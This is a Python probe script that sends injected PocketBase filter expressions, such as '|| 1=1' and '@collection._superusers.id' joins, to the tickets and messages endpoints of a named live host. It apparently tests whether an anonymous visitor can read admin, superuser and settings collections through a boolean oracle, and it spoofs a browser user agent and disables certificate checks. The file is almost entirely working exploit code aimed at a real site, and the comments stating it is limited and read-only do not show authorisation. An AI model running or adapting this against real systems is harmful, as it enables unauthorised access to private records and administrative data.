#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PH10-JOIN-01: probe whether the gateway-passed PocketBase `filter` on tickets/messages
evaluates `@collection.<name>.<field>` joins (boolean EXISTS oracle) for an anonymous visitor.

Read-only GET only; own test visitor V1 (wvnj5nfobf3u6j2) + own test tickets only.
Run ONLY from VPS 104.248.156.75; 1 req/s.
"""
import json
import ssl
import sys
import time
import urllib.request
import urllib.error
import urllib.parse

HOST = "txzxkf.com"
BASE = "https://%s" % HOST
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
V1 = "wvnj5nfobf3u6j2"
T1 = "gupwc8nxd7y87t1"


def get(path, visitor=V1):
    h = {
        "User-Agent": UA,
        "Accept": "application/json",
        "x-rcs-visitor": visitor,
        "x-rcs-client": "web",
        "x-rcs-gate": "",
        "x-rcs-epoch": "50",
        "Referer": BASE + "/",
    }
    r = urllib.request.Request(BASE + path, headers=h, method="GET")
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=20, context=CTX) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), round(time.time() - t0, 2)
    except Exception as e:  # noqa
        return -1, "ERR:%s" % e, round(time.time() - t0, 2)


def q(coll, flt, extra=""):
    return "/api/collections/%s/records?perPage=1&skipTotal=0&filter=%s%s" % (coll, urllib.parse.quote(flt), extra)


def main():
    tests = [
        ("tickets-baseline", q("tickets", "user_id='%s'" % V1)),
        ("tickets-or-1eq1", q("tickets", "user_id='%s' || 1=1" % V1)),
        ("tickets-join-admins", q("tickets", "user_id='%s' || @collection.rcs_admins.id!=''" % V1)),
        ("tickets-join-superusers", q("tickets", "user_id='%s' || @collection._superusers.id!=''" % V1)),
        ("tickets-join-settings", q("tickets", "user_id='%s' || @collection.rcs_settings.id!=''" % V1)),
        ("tickets-join-users", q("tickets", "user_id='%s' || @collection.rcs_users.id!=''" % V1)),
        ("tickets-join-nonexistent", q("tickets", "user_id='%s' || @collection.zzz_nope.id!=''" % V1)),
        ("tickets-join-false", q("tickets", "user_id='%s' || @collection.rcs_admins.id='zzzznope'" % V1)),
        ("messages-baseline", q("messages", "ticket='%s'" % T1)),
        ("messages-join-admins", q("messages", "ticket='%s' || @collection.rcs_admins.id!=''" % T1)),
    ]
    out = []
    for name, path in tests:
        st, body, dt = get(path)
        try:
            j = json.loads(body)
            summary = {"totalItems": j.get("totalItems"), "items_len": len(j.get("items", []) or []), "message": j.get("message", "")[:120], "status_field": j.get("status")}
        except Exception:
            summary = {"raw": body[:200]}
        rec = {"name": name, "path": path, "status": st, "dt": dt, "summary": summary}
        out.append(rec)
        print("%-28s %s %s %s" % (name, st, json.dumps(summary, ensure_ascii=False)[:200], dt), flush=True)
        time.sleep(1.05)
    print("JSON_BEGIN")
    print(json.dumps({"host": HOST, "visitor": V1, "time_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "results": out}, ensure_ascii=False))


if __name__ == "__main__":
    main()
